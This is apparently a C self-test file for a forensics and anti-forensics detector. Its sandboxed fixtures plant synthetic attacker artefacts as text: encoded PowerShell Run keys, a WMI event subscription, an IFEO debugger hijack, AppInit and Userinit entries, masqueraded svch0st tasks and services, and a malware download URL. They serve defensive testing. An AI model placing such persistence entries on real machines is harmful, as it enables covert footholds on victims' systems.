    free(out);
}

static void test_logs_linux_deep(void)
{
    struct forensics_opts o;
    memset(&o, 0, sizeof(o));
    int rc = 0;
    char *out = capture(forensics_run_logs, &o, &rc);
    CHECK(rc > 0);
    CHECK(contains(out, "SEQ-GAP: start=102 end=104 missing=3"));
    CHECK(contains(out, "LOG-CLEAR-TRIPLE"));
    CHECK(count_occurrences(out, "LOG-CLEAR-TRIPLE") == 1);
    CHECK(contains(out, "失败登录=1"));
    free(out);
}

/* 取含 needle 的第一行（静态缓冲，调用方立即断言）。 */
static const char *find_line(const char *hay, const char *needle)
{
    static char line[2048];
    const char *p = strstr(hay, needle);
    if (!p) return NULL;
    const char *start = p;
    while (start > hay && start[-1] != '\n') start--;
    const char *end = strchr(p, '\n');
    size_t n = end ? (size_t)(end - start) : strlen(start);
    if (n >= sizeof(line)) n = sizeof(line) - 1;
    memcpy(line, start, n);
    line[n] = '\0';
    return line;
}

static void test_timeline_linux_deep(void)
{
    struct forensics_opts o;
    memset(&o, 0, sizeof(o));
    int rc = 0;
    char *out = capture(forensics_run_timeline, &o, &rc);
    CHECK(rc >= 0);
    /* 批量时间戳候选（athorne 组）与排除（/usr/lib 组）。 */
    CHECK(contains(out, "BATCH-TIMESTAMP: mtime=2026-11-29 18:15:00"));
    CHECK(contains(out, "BATCH-TIMESTAMP-EXCLUDED: mtime=2026-11-20 10:15:00"));
    CHECK(count_occurrences(out, "BATCH-TIMESTAMP: mtime=") == 1);
    /* timestomp 三方：仅 stomped2.txt 成 CROSS（alice 无日志事件）。
     * 注意：两文件都出现在时间线列表里，断言须落在 CROSS 行本身。 */
    CHECK(count_occurrences(out, "TIMESTOMP-CROSS:") == 1);
    const char *cl = find_line(out, "TIMESTOMP-CROSS:");
    CHECK(cl && contains(cl, "stomped2.txt"));
    CHECK(cl && !contains(cl, "stomped-backup.txt"));
    CHECK(cl && !contains(cl, "machine-id"));
    free(out);
}

static void test_antiforensics_linux(void)
{
    struct forensics_opts o;
    memset(&o, 0, sizeof(o));
    int rc = 0;
    char *out = capture(forensics_run_antiforensics, &o, &rc);
    CHECK(rc == 4);
    CHECK(contains(out, "LOG-CLEAR-TRIPLE=1"));
    CHECK(contains(out, "RECORD-GAP/SEQ-GAP=1"));
    CHECK(contains(out, "BATCH-TIMESTAMP=1"));
    CHECK(contains(out, "TIMESTOMP-CROSS=1"));
    CHECK(contains(out, "存在 4 个反取证信号"));
    free(out);
}

static void test_chains_linux(void)
{
    struct forensics_opts o;
    memset(&o, 0, sizeof(o));
    int rc = 0;
    char *out = capture(forensics_run_chains, &o, &rc);
    CHECK(rc >= 1);
    CHECK(contains(out, "CHAIN:"));
    /* systemd 单元文件：timeline + startup 同 mtime、同用户 root → R1。 */
    CHECK(contains(out, "rule=R1"));
    CHECK(contains(out, "object=evil.service"));
    free(out);
}

/* ---- Windows deep fixture（ground truth 见文件头） ---- */
static void build_win_deep_fixture(void)
{
    cfg_reset();
    set_cfg("[profile.effective]\n"
            "checks.scenario_baseline.expected_values.expected_users = alice\n");

    char *p = spath("C/Users/alice/NTUSER.DAT");
    wfile(p, "x");
    set_mtime(p, 2026, 11, 15, 9, 0);
    spath_release(p);
    p = spath("C/Users/athorne/NTUSER.DAT");
    wfile(p, "x");
    set_mtime(p, 2026, 11, 29, 18, 22);
    spath_release(p);
    p = spath("C/Users/bob/NTUSER.DAT");
    wfile(p, "x");
    set_mtime(p, 2026, 11, 15, 9, 0);
    spath_release(p);
    p = spath("C/Users/Public/keep.txt");
    wfile(p, "public\n");
    set_mtime(p, 2026, 11, 29, 18, 0);
    spath_release(p);

    p = spath("C/Windows/admins.txt");
    wfile(p, "alice\nAdministrator\n");
    spath_release(p);
    /* Run 键：fileless powershell 行（Start-Process 目标为 ProgramData）。 */
    p = spath("C/Windows/runkeys.txt");
    wfile(p, "    EvilRun    REG_SZ    powershell.exe -Command Start-Process C:\\ProgramData\\evil.exe\n"
             "    OneDrive    REG_SZ    C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe\n");
    spath_release(p);
    p = spath("C/Windows/runonce.txt");
    wfile(p, "    EvilOnce    REG_SZ    powershell.exe -enc SQBFAFg=\n");
    spath_release(p);
    p = spath("C/Windows/policies-run.txt");
    wfile(p, "    EvilPol    REG_SZ    C:\\Users\\athorne\\evil.exe\n");
    spath_release(p);
    /* IFEO：notepad 调试器在用户目录（SUSPECT）vs calc 在 System32。 */
    p = spath("C/Windows/ifeo.txt");
    wfile(p, "HKEY_LOCAL_MACHINE\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\notepad.exe\n"
             "    Debugger    REG_SZ    C:\\Users\\athorne\\dbg.exe\n"
             "HKEY_LOCAL_MACHINE\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\calc.exe\n"
             "    Debugger    REG_SZ    C:\\Windows\\System32\\windbg.exe\n");
    spath_release(p);
    /* AppInit：Load=1（候选）。 */
    p = spath("C/Windows/appinit.txt");
    wfile(p, "    AppInit_DLLs    REG_SZ    C:\\Users\\athorne\\evil.dll\n"
             "    LoadAppInit_DLLs    REG_DWORD    0x1\n");
    spath_release(p);
    /* Winlogon：Shell 正常，Userinit 含额外条目。 */
    p = spath("C/Windows/winlogon.txt");
    wfile(p, "    Shell    REG_SZ    explorer.exe\n"
             "    Userinit    REG_SZ    C:\\Windows\\system32\\userinit.exe,C:\\Users\\athorne\\evil.exe\n");
    spath_release(p);
    /* WMI：完整三元组（powershell -enc 消费端）+ 孤儿 filter + 合法三元组。 */
    p = spath("C/Windows/wmi.txt");
    wfile(p, "Filter: Name=EvilFilter Query=SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'\n"
             "Consumer: Name=EvilConsumer CommandLine=powershell.exe -enc SQBFAFg=\n"
             "Binding: Filter=EvilFilter Consumer=EvilConsumer\n"
             "Filter: Name=NoConsumer Query=SELECT * FROM __InstanceCreationEvent\n"
             "Filter: Name=MonitorFilter Query=SELECT * FROM __InstanceModificationEvent WITHIN 300\n"
             "Consumer: Name=MonitorConsumer CommandLine=C:\\Program Files\\Monitor\\agent.exe\n"
             "Binding: Filter=MonitorFilter Consumer=MonitorConsumer\n");
    spath_release(p);
    /* 计划任务：伪装名 svch0st、fileless powershell 任务、合法任务。 */
    p = spath("C/Windows/schtasks.txt");
    wfile(p, "TaskName:  \\svch0st\n"
             "Task To Run:  C:\\Users\\athorne\\svch0st.exe\n"
             "\n"
             "TaskName:  \\EvilPS\n"
             "Task To Run:  powershell -EncodedCommand SQBFAFg=\n"
             "\n"
             "TaskName:  \\Microsoft\\Windows\\UpdateOrchestrator\\Reboot\n"
             "Task To Run:  C:\\Windows\\System32\\MusNotification.exe\n");
    spath_release(p);
    /* 服务：伪装名 svch0st（用户路径）vs Spooler（System32）。 */
    p = spath("C/Windows/services.txt");
    wfile(p, "svch0st|Running|Auto|C:\\Users\\athorne\\svch0st.exe\n"
             "EvilSvc|Running|Auto|C:\\Users\\athorne\\evil.exe\n"
             "Spooler|Running|Auto|C:\\Windows\\System32\\spoolsv.exe\n");
    spath_release(p);
    p = spath("C/Windows/tasklist.csv");
    wfile(p, "\"Image Name\",\"PID\",\"Session Name\",\"Session#\",\"Mem Usage\",\"Status\",\"User Name\",\"CPU Time\",\"Window Title\",\"ExecutablePath\"\n"
             "\"evil.exe\",\"1234\",\"Console\",\"1\",\"5,000 K\",\"Running\",\"ATHORNE-PC\\athorne\",\"0:00:01\",\"N/A\",\"C:\\Users\\athorne\\evil.exe\"\n"
             "\"explorer.exe\",\"2345\",\"Console\",\"1\",\"50,000 K\",\"Running\",\"ATHORNE-PC\\alice\",\"0:05:00\",\"N/A\",\"C:\\Windows\\explorer.exe\"\n");
    spath_release(p);
    p = spath("C/Windows/netstat.txt");
    wfile(p, "  TCP    0.0.0.0:4444           0.0.0.0:0              LISTENING       1234\n"
             "  TCP    0.0.0.0:135            0.0.0.0:0              LISTENING       4\n");
    spath_release(p);
    /* Security.txt：RecordID 100,101,105,106,107-clear,108,109
     *（缺口 102–104；109 为近 ctime 的 athorne 事件，现在-2 天）。 */
    char reltime[32];
    iso_now_minus_days(reltime, sizeof(reltime), 2);
    p = spath("C/Windows/System32/winevt/Logs/Security.txt");
    char *sec = str_fmt("2026-11-29 18:22:10 RecordID=100 EventID=4625 user=athorne src=10.0.0.5 logon failed\n"
                        "2026-11-29 18:23:10 RecordID=101 EventID=4625 user=athorne src=10.0.0.5 logon failed\n"
                        "2026-11-29 18:24:10 RecordID=105 EventID=4624 user=athorne logon success\n"
                        "2026-11-29 18:25:10 RecordID=106 EventID=4720 user=athorne account created\n"
                        "2026-11-29 18:26:10 RecordID=107 EventID=1102 audit log cleared\n"
                        "2026-11-29 18:27:10 RecordID=108 EventID=4624 user=athorne logon success\n"
                        "%s RecordID=109 EventID=4624 user=athorne logon success\n",
                        reltime);
    wfile(p, sec);
    free(sec);
    spath_release(p);
    /* System.txt：bob 的 2020-06-01 事件（佐证 bob 文件的 mtime）。 */
    p = spath("C/Windows/System32/winevt/Logs/System.txt");
    wfile(p, "2020-06-01 10:00:00 RecordID=50 EventID=4624 user=bob logon success\n");
    spath_release(p);
    char epoch[32];
    snprintf(epoch, sizeof(epoch), "%lld\n", (long long)mk_time(2026, 1, 1, 0, 0));
    p = spath("C/Windows/install-date.txt");
    wfile(p, epoch);
    spath_release(p);
    p = spath("C/Windows/update-history.txt");
    wfile(p, "2026-11-20 10:10:00\n2026-11-20 10:15:00\n2026-11-20 10:20:00\n");
    spath_release(p);

    /* timeline 对象：evil.exe（供 chains R3）与批量时间戳文件。 */
    p = spath("C/Users/athorne/evil.exe");
    wfile(p, "MZ fake\n");
    set_mtime(p, 2026, 11, 29, 18, 12);
    spath_release(p);
    static const char *batch_win[] = {
        "C/Users/athorne/batch1.txt", "C/Users/athorne/batch2.txt",
        "C/Users/athorne/batch3.txt", NULL
    };
    for (int i = 0; batch_win[i]; i++) {
        if (i > 0) sleep(1); /* ctime 须相差 >=1 秒 */
        p = spath(batch_win[i]);
        wfile(p, "batch\n");
        set_mtime(p, 2026, 11, 29, 18, 15);
        spath_release(p);
    }
    /* timestomp 对：athorne（日志佐证 ctime）vs bob（日志佐证 mtime）。 */
    p = spath("C/Users/athorne/stomped2.txt");
    wfile(p, "stomped\n");
    set_mtime(p, 2020, 6, 1, 12, 0);
    spath_release(p);
    p = spath("C/Users/bob/stomped-old.txt");
    wfile(p, "stomped\n");
    set_mtime(p, 2020, 6, 1, 12, 0);
    spath_release(p);
    p = spath("C/Users/athorne/notes.txt");
    wfile(p, "evil plan here\n");
    set_mtime(p, 2026, 11, 29, 18, 20);
    spath_release(p);
    p = spath("C/Users/athorne/AppData/Local/Google/Chrome/User Data/Default/History");
    wfile(p, "SQLite format 3 garbage https://evil.example/download/malware.exe end\n");
    set_mtime(p, 2026, 11, 29, 18, 25);
    spath_release(p);
    p = spath("C/Users/athorne/AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup/evil.lnk");
    wfile(p, "lnk\n");
    set_mtime(p, 2026, 11, 29, 18, 12);
    spath_release(p);

    g_scatter_idx = 0;
    scatter_rec(g_sandbox);
}

static void test_startup_win_deep(void)
{
    struct forensics_opts o;
    memset(&o, 0, sizeof(o));
    int rc = 0;
    char *out = capture(forensics_run_startup, &o, &rc);
    CHECK(rc >= 4);
    /* WMI 三元组。 */
    CHECK(contains(out, "wmi-triple"));
    CHECK(contains(out, "filter=EvilFilter consumer=EvilConsumer"));
    CHECK(contains(out, "status=complete"));
    CHECK(contains(out, "MonitorFilter"));
    CHECK(contains(out, "wmi-orphan"));
    CHECK(contains(out, "NoConsumer"));
    /* fileless：WMI 消费端与 RunOnce、计划任务均为 powershell-encoded。 */
    CHECK(count_occurrences(out, "FILELESS-CANDIDATE: powershell-encoded") >= 3);
    CHECK(contains(out, "只报告，不判定为确定后门"));
    /* Run 键变体。 */
    CHECK(contains(out, "RunOnce"));
    CHECK(contains(out, "EvilOnce"));
    CHECK(contains(out, "Policies-Run"));
    CHECK(contains(out, "EvilPol"));
    /* IFEO：notepad 调试器在用户目录标 SUSPECT；calc 在 System32。 */
    CHECK(contains(out, "ifeo"));
    CHECK(contains(out, "image=notepad.exe"));
    CHECK(contains(out, "image=calc.exe"));
    CHECK(contains(out, "调试器在系统目录外"));
    /* AppInit：Load=1 候选。 */
    CHECK(contains(out, "AppInit_DLLs 已启用"));
    /* Winlogon：Userinit 额外条目。 */
    CHECK(contains(out, "Userinit="));
    CHECK(contains(out, "额外条目"));
    /* 伪装名：服务与任务各一处 svch0st（Spooler/Reboot 不标）。 */
    CHECK(count_occurrences(out, "MASQUERADE-CANDIDATE") == 2);
    CHECK(contains(out, "svch0st"));
    CHECK(contains(out, "系统名 svchost"));
    free(out);

    /* 变体对照：AppInit Load=0 时不报警；Winlogon 干净时不报警；
     * IFEO 紧凑单行式亦可解析。 */
    char *p = spath("C/Windows/appinit.txt");
    wfile(p, "    AppInit_DLLs    REG_SZ    C:\\Users\\athorne\\evil.dll\n"
             "    LoadAppInit_DLLs    REG_DWORD    0x0\n");
    spath_release(p);
    p = spath("C/Windows/winlogon.txt");
    wfile(p, "    Shell    REG_SZ    explorer.exe\n"
             "    Userinit    REG_SZ    C:\\Windows\\system32\\userinit.exe\n");
    spath_release(p);
    p = spath("C/Windows/ifeo.txt");
    wfile(p, "ImageFileExecutionOptions\\regedit.exe\\Debugger    REG_SZ    C:\\Users\\athorne\\dbg2.exe\n");
    spath_release(p);
    memset(&o, 0, sizeof(o));
    out = capture(forensics_run_startup, &o, &rc);
    CHECK(!contains(out, "AppInit_DLLs 已启用"));
    CHECK(contains(out, "未启用，不报警"));
    CHECK(contains(out, "Userinit=C:\\Windows\\system32\\userinit.exe"));
    CHECK(!contains(out, "额外条目"));
    CHECK(contains(out, "image=regedit.exe"));
    CHECK(contains(out, "调试器在系统目录外"));
    free(out);
}

static void test_logs_win_deep(void)
{
    struct forensics_opts o;
    memset(&o, 0, sizeof(o));
    int rc = 0;
    char *out = capture(forensics_run_logs, &o, &rc);
    CHECK(rc > 0);
    CHECK(contains(out, "RECORD-GAP: start=102 end=104 missing=3"));
    CHECK(contains(out, "LOG-CLEAR-TRIPLE"));
    CHECK(count_occurrences(out, "LOG-CLEAR-TRIPLE") == 1);
    CHECK(contains(out, "失败登录=2"));
    CHECK(contains(out, "用户创建=1"));
    CHECK(contains(out, "日志清理=1"));
    free(out);
}

static void test_timeline_win_deep(void)
{
    struct forensics_opts o;
    memset(&o, 0, sizeof(o));
    o.path = "C:/Users";
    int rc = 0;
    char *out = capture(forensics_run_timeline, &o, &rc);
    CHECK(rc >= 0);
    CHECK(contains(out, "BATCH-TIMESTAMP: mtime=2026-11-29 18:15:00"));
    CHECK(count_occurrences(out, "BATCH-TIMESTAMP: mtime=") == 1);
    /* timestomp 三方：仅 athorne 成 CROSS（bob 的日志佐证 mtime）。
     * 注意：两文件都出现在时间线列表里，断言须落在 CROSS 行本身。 */
    CHECK(count_occurrences(out, "TIMESTOMP-CROSS:") == 1);
    const char *cl = find_line(out, "TIMESTOMP-CROSS:");
    CHECK(cl && contains(cl, "stomped2.txt"));
    CHECK(cl && !contains(cl, "stomped-old.txt"));
    free(out);
}

static void test_antiforensics_win(void)
{
    struct forensics_opts o;
    memset(&o, 0, sizeof(o));
    int rc = 0;
    char *out = capture(forensics_run_antiforensics, &o, &rc);
    CHECK(rc == 4);
    CHECK(contains(out, "LOG-CLEAR-TRIPLE=1"));
    CHECK(contains(out, "RECORD-GAP/SEQ-GAP=1"));
    CHECK(contains(out, "BATCH-TIMESTAMP=1"));
    CHECK(contains(out, "TIMESTOMP-CROSS=1"));
    free(out);
}

static void test_chains_win(void)
{
    struct forensics_opts o;
    memset(&o, 0, sizeof(o));
    int rc = 0;
    char *out = capture(forensics_run_chains, &o, &rc);
    CHECK(rc >= 1);
    CHECK(contains(out, "CHAIN:"));
    /* evil.exe：timeline+find-media+startup+procs 四节同对象（find-media
     * 亦标 .exe 为可疑扩展名）；仅 2 条已知时间且用户不一致（tasklist
     * 为 DOMAIN\user 形式）→ R3，链 user 写 unknown（已知限制）。 */
    CHECK(contains(out, "rule=R3"));
    CHECK(contains(out, "object=evil.exe"));
    CHECK(contains(out, "sections=4 (timeline+find-media+startup+procs)"));
    free(out);
}

static void test_report_chains_section(void)
{
    /* report 第 10 节 chains 存在、未决问题改 11；机读条目不受影响。 */
    struct forensics_opts o;
    memset(&o, 0, sizeof(o));
    int rc = 0;
    char *out = capture(forensics_run_report, &o, &rc);
    CHECK(rc == 0);
    CHECK(contains(out, "## 10. chains"));
    CHECK(contains(out, "## 11. 未决问题"));
    CHECK(contains(out, "10. chains"));
    CHECK(contains(out, "11. 未决问题"));
    CHECK(contains(out, "CHAIN:"));
    free(out);
}

/* ---- negative 对照（独立沙箱） ---- */

/* Windows 仅轮转：RecordID 连续、无清除 → 不报三联，只记单信号。 */
static void test_logs_win_rotation_only(void)
{
    char tmpl[] = "/tmp/m5-neg-win-XXXXXX";
    if (!mkdtemp(tmpl)) { g_fail++; return; }
    char *p = str_fmt("%s/C/Windows/admins.txt", tmpl);
    wfile(p, "alice\nAdministrator\n");
    free(p);
    p = str_fmt("%s/C/Windows/System32/winevt/Logs/Security.txt", tmpl);
    wfile(p, "2026-11-29 18:00:00 RecordID=500 EventID=4624 user=alice logon success\n"
             "2026-11-29 18:01:00 RecordID=501 EventID=4624 user=alice logon success\n"
             "2026-11-29 18:02:00 RecordID=502 EventID=4624 user=alice logon success\n");
    free(p);
    p = str_fmt("%s/C/Windows/install-date.txt", tmpl);
    char epoch[32];
    snprintf(epoch, sizeof(epoch), "%lld\n", (long long)mk_time(2026, 1, 1, 0, 0));
    wfile(p, epoch);
    free(p);

    char saved[PATH_MAX];
    snprintf(saved, sizeof(saved), "%s", g_sandbox);
    snprintf(g_sandbox, sizeof(g_sandbox), "%s", tmpl);
    setenv("CCS_AUDIT_ROOT", g_sandbox, 1);

    struct forensics_opts o;
    memset(&o, 0, sizeof(o));
    int rc = 0;
    char *out = capture(forensics_run_logs, &o, &rc);
    CHECK(rc > 0);
    CHECK(!contains(out, "LOG-CLEAR-TRIPLE"));
    CHECK(contains(out, "单信号"));
    CHECK(contains(out, "残留索引=1"));
    free(out);

    snprintf(g_sandbox, sizeof(g_sandbox), "%s", saved);
    setenv("CCS_AUDIT_ROOT", g_sandbox, 1);
    rm_rf(tmpl);
}

/* Linux 仅清除：有清除标记、无缺口、首 seq=1 → 不报三联，只记单信号。 */
static void test_logs_linux_clear_only(void)
{
    char tmpl[] = "/tmp/m5-neg-lin-XXXXXX";
    if (!mkdtemp(tmpl)) { g_fail++; return; }
    char *p = str_fmt("%s/etc/passwd", tmpl);
    wfile(p, "root:x:0:0:root:/root:/bin/bash\n"
             "alice:x:1000:1000:Alice:/home/alice:/bin/bash\n");
    free(p);
    p = str_fmt("%s/etc/machine-id", tmpl);
    wfile(p, "0123456789abcdef0123456789abcdef\n");
    free(p);
    p = str_fmt("%s/var/log/auth.log", tmpl);
    wfile(p, "Nov 29 18:20:00 host auditd: audit log cleared\n");
    free(p);
    p = str_fmt("%s/var/log/audit/audit.log", tmpl);
    wfile(p, "type=SYSCALL msg=audit(1793455200:1): arch=c000003e syscall=59 success=yes\n"
             "type=SYSCALL msg=audit(1793455260:2): arch=c000003e syscall=59 success=yes\n"
             "type=SYSCALL msg=audit(1793455320:3): arch=c000003e syscall=59 success=yes\n");
    free(p);

    char saved[PATH_MAX];
    snprintf(saved, sizeof(saved), "%s", g_sandbox);
    snprintf(g_sandbox, sizeof(g_sandbox), "%s", tmpl);
    setenv("CCS_AUDIT_ROOT", g_sandbox, 1);

    struct forensics_opts o;
    memset(&o, 0, sizeof(o));
    int rc = 0;
    char *out = capture(forensics_run_logs, &o, &rc);
    CHECK(rc > 0);
    CHECK(!contains(out, "LOG-CLEAR-TRIPLE"));
    CHECK(!contains(out, "SEQ-GAP:"));
    CHECK(contains(out, "单信号"));
    CHECK(contains(out, "清除=1"));
    free(out);

    snprintf(g_sandbox, sizeof(g_sandbox), "%s", saved);
    setenv("CCS_AUDIT_ROOT", g_sandbox, 1);
    rm_rf(tmpl);
}

void run_m5_deep_forensics_selftests(void)
{
    char tmpl[] = "/tmp/m5-deep-forensics-XXXXXX";
    if (!mkdtemp(tmpl)) {
        fprintf(stderr, "selftest_m5_deep_forensics: mkdtemp failed\n");
        g_fail++;
        return;
    }
    snprintf(g_sandbox, sizeof(g_sandbox), "%s", tmpl);
    const char *old = getenv("CCS_AUDIT_ROOT");
    if (old) {
        snprintf(g_old_root, sizeof(g_old_root), "%s", old);
        g_had_old_root = 1;
    }
    setenv("CCS_AUDIT_ROOT", g_sandbox, 1);

    /* 纯函数组（不依赖夹具）。 */
    test_record_gaps();
    test_logclear_triple();
    test_batch_groups();
    test_timestomp_cross();
    test_fileless_classify();
    test_name_distance();
    test_wmi_triple();
    test_chains_synthetic();

    /* Linux deep 夹具组。 */
    build_linux_deep_fixture();
    test_startup_linux_deep();
    test_logs_linux_deep();
    test_timeline_linux_deep();
    test_antiforensics_linux();
    test_chains_linux();
    cfg_reset();

    /* Windows deep 夹具组：同一沙箱根内另建 C/ 树（Linux 夹具文件仍在，
     * 但 Windows 分支只走 C:/...，互不干扰；散布 mtime 已覆盖全树）。 */
    build_win_deep_fixture();
    test_startup_win_deep();
    test_logs_win_deep();
    test_timeline_win_deep();
    test_antiforensics_win();
    test_chains_win();
    test_report_chains_section();
    cfg_reset();

    /* negative 对照（独立沙箱）。 */
    test_logs_win_rotation_only();
    test_logs_linux_clear_only();
    cfg_reset();

    if (g_had_old_root) setenv("CCS_AUDIT_ROOT", g_old_root, 1);
    else unsetenv("CCS_AUDIT_ROOT");
    rm_rf(g_sandbox);
    printf("selftest_m5_deep_forensics: PASS %d FAIL %d SKIP %d\n", g_pass, g_fail, g_skip);
}
